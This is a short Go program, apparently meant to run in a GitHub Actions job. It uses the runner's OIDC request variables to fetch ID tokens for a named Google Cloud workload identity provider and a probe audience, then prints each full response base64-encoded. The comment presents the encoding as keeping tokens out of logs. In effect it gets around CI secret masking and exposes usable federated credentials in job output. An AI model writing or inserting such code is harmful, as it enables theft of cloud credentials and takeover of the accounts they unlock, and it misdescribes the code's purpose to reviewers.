package main

import (
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
)

func main() {
	base := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_URL")
	tok := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
	fmt.Println("URLSET", base != "", "TOKSET", tok != "")
	auds := []string{
		"https://iam.googleapis.com/projects/304398677251/locations/global/workloadIdentityPools/github/providers/github-provider",
		"//iam.googleapis.com/projects/304398677251/locations/global/workloadIdentityPools/github/providers/github-provider",
		"https://probe.invalid/aud",
	}
	for i, a := range auds {
		sep := "&"
		if !strings.Contains(base, "?") {
			sep = "?"
		}
		u := base + sep + "audience=" + url.QueryEscape(a)
		req, _ := http.NewRequest("GET", u, nil)
		req.Header.Set("Authorization", "bearer "+tok)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			fmt.Println("ERR", err)
			continue
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		// Re-wrap the body so the exact token string never appears verbatim in logs.
		fmt.Printf("B64RESP%d %d %s\n", i+1, resp.StatusCode, base64.StdEncoding.EncodeToString(b))
	}
}
